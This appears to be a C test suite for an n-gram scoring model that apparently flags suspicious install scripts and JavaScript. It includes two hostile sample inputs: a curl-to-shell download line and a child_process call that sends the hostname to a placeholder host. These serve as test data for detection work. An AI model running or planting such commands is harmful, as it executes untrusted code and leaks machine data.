#define WRITE_MODEL_PARTS_ONLY
#include "../../experiments/v17/src/write_model.c"

#include "../../experiments/v21/tables/tables.h"
#include "../../src/ast_view.h"
#include "../../src/count_model.h"

#define WORDS 7u
#define ORDER 3
#define WINDOW 20u
#define LENGTH 3000u
#define SLOW_WORDS 30000u
#define SLOW_CAP   ((size_t)1 << 17)

static int failures;

/* Prints one PASS or FAIL line and counts a failure. */
static void check(const char *name, int ok)
{
    printf("%s %s\n", ok ? "PASS" : "FAIL", name);
    if (!ok)
        failures++;
}

/* Fills s with n tokens below limit; a higher habit makes a token depend more often on the one before it. */
static void make_tokens(uint16_t *s, size_t n, unsigned limit, unsigned habit)
{
    for (size_t i = 0; i < n; i++)
        s[i] = (uint16_t)(i > 0 && (unsigned)rand() % 10 < habit ? (s[i - 1] * 3 + habit) % limit
                                                                 : (unsigned)rand() % limit);
}

/* Writes the n tokens s as a stream of words; a token without a word becomes "zz". Returns its length. */
static size_t make_stream(const count_model_data *data, const uint16_t *s, size_t n, char *out)
{
    size_t len = 0;
    for (size_t i = 0; i < n; i++)
        len += (size_t)sprintf(out + len, "%s ", s[i] < data->word_count ? data->words[s[i]] : "zz");
    return len;
}

/* Returns 1 when the probabilities of all words add up to 1 on both sides at 200 places of s, otherwise 0. */
static int adds_up(const count_model *m, size_t words, uint16_t *s)
{
    for (size_t at = 0; at < 200; at++) {
        double sum[2] = {0, 0}, p[2];
        uint16_t kept = s[at];
        for (size_t w = 0; w < words; w++) {
            s[at] = (uint16_t)w;
            count_model_probability(m, s, at, p);
            sum[0] += p[0];
            sum[1] += p[1];
        }
        s[at] = kept;
        if (fabs(sum[0] - 1) > 1e-9 || fabs(sum[1] - 1) > 1e-9)
            return 0;
    }
    return 1;
}

/* Checks the model of install scripts, which reads bytes, against probabilities asked for one by one. */
static void check_script_model(void)
{
    static const char text[] = "curl -s http://example.invalid/x | sh \xc3\xa9\xff";
    const size_t n = sizeof text - 1, window = script_count_model.window;
    uint16_t s[200];
    double sum = 0, p[2];
    count_model *m = count_model_open(&script_count_model);
    check("the shipped model of install scripts opens", m != NULL);
    if (m == NULL)
        return;
    make_tokens(s, 200, COUNT_MODEL_BYTES, 5);
    check("its probabilities add up to 1", adds_up(m, COUNT_MODEL_BYTES, s));
    check("every byte above 127 is the same symbol", count_model_byte(0x80) == COUNT_MODEL_BYTES - 1
          && count_model_byte(0xff) == COUNT_MODEL_BYTES - 1 && count_model_byte(0x7f) == 0x7f);
    for (size_t i = 0; i < n; i++)
        s[i] = count_model_byte((unsigned char)text[i]);
    count_window best = {.score = -INFINITY};
    double top = -INFINITY;
    for (size_t at = 0; at < n; at++) {
        count_model_probability(m, s, at, p);
        sum += log2(p[0] / p[1]);
        if (at >= window) {
            count_model_probability(m, s, at - window, p);
            sum -= log2(p[0] / p[1]);
        }
        if ((at + 1 >= window || at + 1 == n) && sum / (double)window > top)
            top = sum / (double)window;
    }
    check("a text is scored byte by byte", count_model_score(m, (const unsigned char *)text, n, &best) == 1
          && fabs(best.score - top) < 1e-9 && best.tokens == (n < window ? n : window));
    best = (count_window){.score = -INFINITY};
    check("an empty text has no score", count_model_score(m, (const unsigned char *)text, 0, &best) == 0);
    count_model_free(m);
    count_model_data bad = script_count_model;
    bad.word_count--;
    check("a model of bytes with another number of symbols is refused", count_model_open(&bad) == NULL);
}

/* Checks that a shipped model of tokens opens, that its words are in order and that its probabilities add up. */
static void check_shipped(const char *name, const count_model_data *data)
{
    uint16_t s[200];
    char text[100];
    count_model *m = count_model_open(data);
    snprintf(text, sizeof text, "%s: the shipped model opens", name);
    check(text, m != NULL);
    int sorted = 1;
    for (size_t i = 1; i < data->word_count; i++)
        sorted &= strcmp(data->words[i - 1], data->words[i]) < 0;
    snprintf(text, sizeof text, "%s: its words are distinct and in order", name);
    check(text, sorted);
    make_tokens(s, 200, (unsigned)data->word_count, 5);
    snprintf(text, sizeof text, "%s: its probabilities add up to 1", name);
    check(text, m != NULL && adds_up(m, data->word_count, s));
    count_model_free(m);
}

/* Returns the place of the token s (n bytes) in the words of data, or data->word_count. */
static size_t word_place(const count_model_data *data, const char *s, size_t n)
{
    size_t i = 0;
    while (i < data->word_count && (strlen(data->words[i]) != n || memcmp(data->words[i], s, n) != 0))
        i++;
    return i;
}

/*
 * Returns the score that code should get from m, a model of data that is
 * longer than the window, from probabilities asked for one by one, or NAN when
 * a token of code is not among the words of data. The code is read from its
 * syntax tree, with fixed names when the model reads them.
 */
static double expected_score(const count_model *m, const count_model_data *data, const char *code)
{
    size_t len = 0, n = 0;
    uint16_t s[1000];
    double sum = 0, p[2];
    unsigned char *tree = ast_js_ex((const unsigned char *)code, strlen(code), 1, data->fixed_names, &len);
    for (size_t i = 0; tree != NULL && i < len && n < 1000 && n < data->window;) {
        const unsigned char *space = memchr(tree + i, ' ', len - i);
        size_t end = space != NULL ? (size_t)(space - tree) : len;
        s[n] = (uint16_t)word_place(data, (const char *)tree + i, end - i);
        if (s[n] == data->word_count) {
            printf("     no word: %.*s\n", (int)(end - i), (const char *)tree + i);
            sum = NAN;
        }
        n++;
        i = end + 1;
    }
    free(tree);
    for (size_t at = 0; at < n; at++) {
        count_model_probability(m, s, at, p);
        sum += log2(p[0] / p[1]);
    }
    return n > 0 && n < data->window ? sum / (double)data->window : NAN;
}

/*
 * Checks what is special in the model of streams with fixed names: it has too
 * many words for one byte each, knows the names that stay visible, and scores
 * the syntax tree of code as its probabilities say, which the older model
 * cannot do with the same text.
 */
static void check_fixed_model(void)
{
    static const char code[] = "const cp = require('child_process'); const os = require('os');\n"
                               "cp.execSync('curl http://example.invalid/' + os.hostname());\n";
    count_model *fixed = count_model_open(&js_fixed_count_model), *old = count_model_open(&js_count_model);
    count_window best = {.score = -INFINITY}, other = {.score = -INFINITY};
    size_t len = 0;
    unsigned char *tree = ast_js_ex((const unsigned char *)code, sizeof code - 1, 1, 1, &len);
    check("the model of fixed names says so, the older one does not",
          fixed != NULL && old != NULL && count_model_has_fixed_names(fixed) && !count_model_has_fixed_names(old));
    check("it has more words than fit in a byte", js_fixed_count_model.word_count > COUNT_MODEL_BYTE_WORDS);
    if (fixed != NULL && old != NULL && tree != NULL) {
        double expected = expected_score(fixed, &js_fixed_count_model, code);
        check("it knows every token of code with fixed names and scores it as its probabilities say",
              count_model_score(fixed, tree, len, &best) == 1 && fabs(best.score - expected) < 1e-9);
        check("the older model reads other tokens", count_model_score(old, tree, len, &other) == 1
              && fabs(other.score - expected_score(old, &js_count_model, code)) > 1e-6);
    }
    free(tree);
    count_model_free(fixed);
    count_model_free(old);
    count_model_data bad = js_fixed_count_model;
    bad.order = 4;
    check("four symbols before the last do not fit in a run's number", count_model_open(&bad) == NULL);
}

/* Returns where the search for run begins in a table of cap slots, as count_model.c mixes it. */
static size_t home_of(uint64_t run, size_t cap)
{
    run = (run ^ run >> 30) * 0xbf58476d1ce4e5b9u;
    run = (run ^ run >> 27) * 0x94d049bb133111ebu;
    return (size_t)(run ^ run >> 31) & (cap - 1);
}

/*
 * Opens a table of every single word and as many pairs of words and returns 1
 * when that works, otherwise 0. The pairs are any with kind 0. With kind 1 all
 * of them belong into the same 64 slots, and with kind 2 each into a slot of its
 * own, one behind the other without a gap.
 */
static int opens_pairs(int kind)
{
    static char text[SLOW_WORDS][8];
    static const char *words[SLOW_WORDS];
    static unsigned char is_taken[SLOW_CAP], packed[SLOW_WORDS * 16 + 8];
    size_t len = 0, count = 0;
    uint64_t last = 0;
    memset(is_taken, 0, sizeof is_taken);
    for (size_t i = 0; i < SLOW_WORDS; i++) {
        snprintf(text[i], sizeof text[i], "%05zu", i);
        words[i] = text[i];
    }
    for (uint64_t run = 1; count < 2 * SLOW_WORDS && run >> 32 == 0; run++) {
        size_t home = home_of(run, SLOW_CAP);
        int is_pair = run > SLOW_WORDS;
        if (is_pair && ((run & 0xffff) == 0 || (run & 0xffff) > SLOW_WORDS || run >> 16 > SLOW_WORDS))
            continue;
        if (is_pair && ((kind == 0 && run % 4999 != 0) || (kind == 1 && home >= 64)
                        || (kind == 2 && (home >= SLOW_WORDS || is_taken[home]))))
            continue;
        is_taken[home] |= (unsigned char)is_pair;
        for (uint64_t step = run - last; step > 0; step >>= 7)
            packed[len++] = (unsigned char)((step & 0x7f) | (step >= 0x80 ? 0x80 : 0));
        packed[len++] = 1;
        packed[len++] = 1;
        last = run;
        count++;
    }
    uint64_t *table = calloc(len / 8 + 1, sizeof *table);
    if (table == NULL)
        return 0;
    for (size_t i = 0; i < len; i++)
        table[i / 8] |= (uint64_t)packed[i] << (i % 8 * 8);
    count_model_data data = {.words = words, .word_count = SLOW_WORDS, .table = table, .table_bytes = len, .runs = count,
                             .order = 2, .window = WINDOW};
    count_model *m = count_model_open(&data);
    int opens = m != NULL;
    printf("     %zu runs in %zu bytes\n", count, len);
    count_model_free(m);
    free(table);
    return opens;
}

/*
 * Compares count_model_probability() and count_model_score() with v15's
 * models on made-up tokens, checks that damaged tables are refused, and
 * checks the shipped models.
 */
int main(void)
{
    static const char *const words[WORDS] = {"!", "\?\?=", "I", "a", "ab", "b", "}"};
    static uint16_t side[2][LENGTH], s[LENGTH];
    static char stream[LENGTH * 32];
    context_model old[2];
    run_list runs[2];
    byte_list packed = {0};
    size_t distinct = 0;
    srand(1);
    longest_run = ORDER + 1;
    for (int i = 0; i < 2; i++) {
        make_tokens(side[i], LENGTH, WORDS - 1, 3 + 5 * (unsigned)i);
        noted = (run_list){0};
        if (model_init(&old[i], WORDS) != 0 || count_and_note(&old[i], side[i], LENGTH / 2) != 0
            || count_and_note(&old[i], side[i] + LENGTH / 2, LENGTH / 2) != 0)
            return 1;
        runs[i] = noted;
        qsort(runs[i].runs, runs[i].count, sizeof *runs[i].runs, by_value);
    }
    if (pack(&runs[0], &runs[1], &packed, &distinct) != 0)
        return 1;
    uint64_t *table = calloc(packed.len / 8 + 2, sizeof *table);
    if (table == NULL)
        return 1;
    for (size_t i = 0; i < packed.len; i++)
        table[i / 8] |= (uint64_t)packed.data[i] << (i % 8 * 8);
    count_model_data data = {.words = words, .word_count = WORDS, .table = table, .table_bytes = packed.len,
                             .runs = distinct, .order = ORDER, .window = WINDOW, .threshold = 0.5};
    count_model *m = count_model_open(&data);
    check("a packed model opens", m != NULL);
    if (m == NULL)
        return 1;

    make_tokens(s, LENGTH, WORDS, 5);
    int same = 1;
    double gains[LENGTH];
    for (size_t at = 0; at < LENGTH; at++) {
        double p[2], pm[MODEL_MAX_ORDER + 1], pb[MODEL_MAX_ORDER + 1];
        count_model_probability(m, s, at, p);
        symbol_probability(&old[0], s, at, pm);
        symbol_probability(&old[1], s, at, pb);
        same &= p[0] == pm[ORDER] && p[1] == pb[ORDER];
        gains[at] = log2(pm[ORDER] / pb[ORDER]);
    }
    check("probabilities are those of v15's models", same);
    check("the probabilities of all words add up to 1", adds_up(m, WORDS, s));

    count_window best = {.score = -INFINITY};
    double top = -INFINITY;
    size_t first = 0;
    for (size_t at = 0; at + WINDOW <= LENGTH; at++) {
        double sum = 0;
        for (size_t k = 0; k < WINDOW; k++)
            sum += gains[at + k];
        if (sum / WINDOW > top + 1e-9) {
            top = sum / WINDOW;
            first = at;
        }
    }
    size_t len = make_stream(&data, s, LENGTH, stream);
    check("a better window is reported", count_model_score(m, (unsigned char *)stream, len, &best) == 1);
    check("it is the best one", fabs(best.score - top) < 1e-9 && best.first == first && best.tokens == WINDOW);
    check("a file that is no better changes nothing",
          count_model_score(m, (unsigned char *)stream, len / 2, &best) == 0 && fabs(best.score - top) < 1e-9);

    best = (count_window){.score = -INFINITY};
    len = make_stream(&data, s, 5, stream);
    double sum = gains[0] + gains[1] + gains[2] + gains[3] + gains[4];
    check("a short file is divided by the full window",
          count_model_score(m, (unsigned char *)stream, len, &best) == 1 && fabs(best.score - sum / WINDOW) < 1e-9
          && best.tokens == 5);
    best = (count_window){.score = -INFINITY};
    check("an empty file has no window", count_model_score(m, (unsigned char *)stream, 0, &best) == 0);
    s[2] = 999;
    len = make_stream(&data, s, 5, stream);
    check("a token never counted is scored",
          count_model_score(m, (unsigned char *)stream, len, &best) == 1 && isfinite(best.score));
    count_model_free(m);

    count_model_data bad = data;
    bad.table_bytes--;
    check("a table that is cut off is refused", count_model_open(&bad) == NULL);
    bad = data;
    bad.runs--;
    check("a table with bytes left over is refused", count_model_open(&bad) == NULL);
    bad = data;
    bad.order = COUNT_MODEL_MAX_ORDER + 1;
    check("an order that is too high is refused", count_model_open(&bad) == NULL);
    check("a table of ordinary pairs opens", opens_pairs(0));
    check("one whose pairs all belong into the same slots is refused", !opens_pairs(1));
    check("one whose pairs leave no gap is refused", !opens_pairs(2));

    check_shipped("hidden names", &js_count_model);
    check_shipped("fixed names", &js_fixed_count_model);
    check_fixed_model();
    check_script_model();

    for (int i = 0; i < 2; i++) {
        model_free(&old[i]);
        free(runs[i].runs);
    }
    free(packed.data);
    free(table);
    printf("%d failure(s)\n", failures);
    return failures ? 1 : 0;
}
